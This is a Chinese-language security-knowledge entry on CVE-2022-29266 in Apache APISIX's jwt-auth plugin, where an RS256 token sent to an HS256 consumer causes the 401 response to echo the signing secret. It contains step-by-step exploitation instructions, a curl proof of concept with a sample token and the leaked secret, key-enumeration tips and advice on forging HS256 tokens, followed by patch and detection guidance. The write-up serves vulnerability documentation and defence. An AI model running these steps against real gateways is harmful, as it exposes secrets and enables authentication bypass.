---
id: web-generic-jwt-apisix-jwt-auth-rs256-error-secret-leak
title: CVE-2022-29266 APISIX jwt-auth：给 HS256 consumer 发 RS256 令牌，401 错误消息回显原始 secret
type: scenario
domain: web
path: web/generic/jwt
technique: apisix-jwt-auth-rs256-token-error-message-secret-leak
aliases:
- CVE-2022-29266
- APISIX jwt-auth 密钥泄漏
- lua-resty-jwt secret leak
- Decode secret is not a valid cert/public key
tags:
- jwt
- apisix
- jwt-auth
- lua-resty-jwt
- secret-leak
- information-disclosure
- auth-bypass
cve:
- CVE-2022-29266
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: Apache APISIX < 2.13.1
verification:
  verified_by: verifier-V826
  verified_at: '2026-11-15T19:03:03+08:00'
  notes: '已对照原文与全部 24 张图核对：consumer 配置 key=Vul_test/secret=admin_admin、Dashboard 建路由/插件步骤、jwt-auth.lua 两处 return 401 {message=jwt_obj.reason}、diff 修复改为 core.log.error 后固定 401、401 回显 Decode secret is not a valid cert/public key: admin_admin 均与原文一致；受影响版本原文明确 < 2.13.1 已标注，测试环境 APISIX/2.6 未误当区间；原文未演示用泄露 secret 伪造 HS256 令牌（仅泄漏原语+标准利用推论），PoC 未在本机复现。'
---

## 一句话结论

APISIX 的 jwt-auth 插件在 consumer 配置为 HS256、攻击者却提交 RS256 签名的令牌时，底层 lua-resty-jwt 会把「HS256 的 symmetric secret 当作 RSA 公钥解析失败」的原始 secret 拼进错误消息并原样回显在 401 响应里，攻击者因此拿到该 consumer 的签名密钥，可据此伪造 HS256 令牌通过 jwt-auth 认证（CVE-2022-29266）。

## 原理

- jwt-auth 先按令牌 payload 中的 `key` 找到对应 consumer，再根据 consumer 配置的算法取出验签密钥：HS256 consumer 取的是 `secret` 字符串。
- 随后 `jwt:verify_jwt_obj(auth_secret, jwt_obj)` 按令牌头部的 `alg` 验签。此时令牌是 RS256（非对称），而到手的是 HS256 的对称 secret 字符串；lua-resty-jwt 会尝试把该 secret 当作 RSA 证书/公钥解析，解析失败。
- 解析失败的错误原因字符串中包含原始 secret 值（如 `Decode secret is not a valid cert/public key: <secret>`），而 `jwt-auth.lua` 的 `_M.rewrite()` 在 `jwt_obj.valid` / `jwt_obj.verified` 为假时直接 `return 401, {message = jwt_obj.reason}`，把内部错误原文返回给客户端。
- 危害：secret 是对称签名密钥，泄露即可离线为任意 payload（如其他用户/管理员的 `key`）签发合法 HS256 令牌，绕过 jwt-auth 对路由的认证。
- 修复（2.13.1 / PR 6846 等）：不再把 `jwt_obj.reason` 放进响应，只写服务端日志，统一返回固定 401 消息。

## 触发条件

- Apache APISIX < 2.13.1，启用 jwt-auth 插件的路由可被访问。
- 目标 consumer 使用 HS256（默认算法）且配置了 `secret`。
- 攻击者知道该 consumer 的 `key`（consumer key 常为可预测的用户名/字符串；且错误的 key 会返回 `Invalid user key in JWT token`，可据此把可用 key 与不存在的 key 区分开做枚举）。

## 利用步骤

1. 确认路由启用 jwt-auth，且可通过 URL 参数 `jwt=` 携带令牌（也支持 Header/Cookie 方式）。
2. 构造一个 RS256 令牌：header `{"alg":"RS256","typ":"JWT"}`，payload `{"key":"<目标 consumer key>"}`，用任意自生成的 RSA 私钥签名（jwt.io 默认密钥对即可，无需与目标服务端配置有对应关系）。
3. 把该 RS256 令牌发给受保护路由：`GET /<route>?jwt=<RS256 token>`。
4. 从 401 响应体的 `message` 字段中读取回显的原始 secret。
5. 用泄露的 secret 以 HS256 为任意 payload 签发令牌，正常访问受该 consumer 权限保护的接口。

## PoC

```bash
# 1) 用任意 RSA 密钥对构造 RS256 令牌（jwt.io 默认密钥即可）
#    header: {"alg":"RS256","typ":"JWT"}  payload: {"key":"Vul_test"}
RS256_TOKEN='eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJrZXkiOiJWdWxfdGVzdCJ9.Q-psC9EqmVdjSSQW4gjNl_pcBt_vKoQbWz6j_YI-yHXOurShJIkceShVSHU2XZfH1E5g5pwOQ_JizDC_mp95_3FTv6j6ECcRdUOsXrMP8L5CJhNJhNh-UddrpBfep4WWn-bZsJV2mYyp4fLAXwMVH2JsOPRi9nkuR4_F8ZJzU-2KwrIRBDGo8NsgVpYhuQcjIDRBOmKloBzqdPKXbVPFetkDgqJgN0jLSuYV7mKJSN2R6XLF62gtZilf03pIf9UQFs7XE5kY2H4BSOBIZlD3ET6pvpo1PJRVmvxBU9_y7DfMkUzkq9S3gihsabHGuybKOUbQ_GqOGv_knule8wTimg'

# 2) 发给受 jwt-auth 保护的路由，响应回显 consumer 的 secret
curl "http://127.0.0.1:9080/Vul_test?jwt=${RS256_TOKEN}" -i
# HTTP/1.1 401
# {"message":"Decode secret is not a valid cert\/public key: admin_admin"}
```

（令牌与 secret 为文章演示环境取值；正式利用时自生成 RSA 密钥对即可。）

## 变体与关联

- consumer key 存在性探测：payload 中 key 不存在时返回固定 `Invalid user key in JWT token`，与 secret 回显的报错不同，可用于确认哪些 key 有效。
- 同插件另一处回显：`consumer` 查找成功但验签失败时走 `jwt_obj.verified` 分支，同样回显 `jwt_obj.reason`。
- 关联思路：拿到 secret 后即等价于「已知 HS256 密钥」的 JWT 伪造场景，可结合 `kid`/`jku` 等其它 JWT 绕过手法。

## 检测与防御

- 升级 APISIX 到 2.13.1+，或按官方补丁把 jwt-auth 的验签失败响应改为固定文案、错误详情只进日志。
- 检测：401 响应体出现 `Decode secret is not a valid cert/public key`、`Invalid user key in JWT token` 等插件内部错误原文；同一来源短时间大量提交不同 `alg`（RS256/HS256 混用）或不同 `key` 的令牌。
- 加固：jwt-auth 插件统一使用强随机 secret 并轮换；限制受保护路由的错误信息透出，网关层统一错误页；consumer key 避免使用可枚举的用户名。
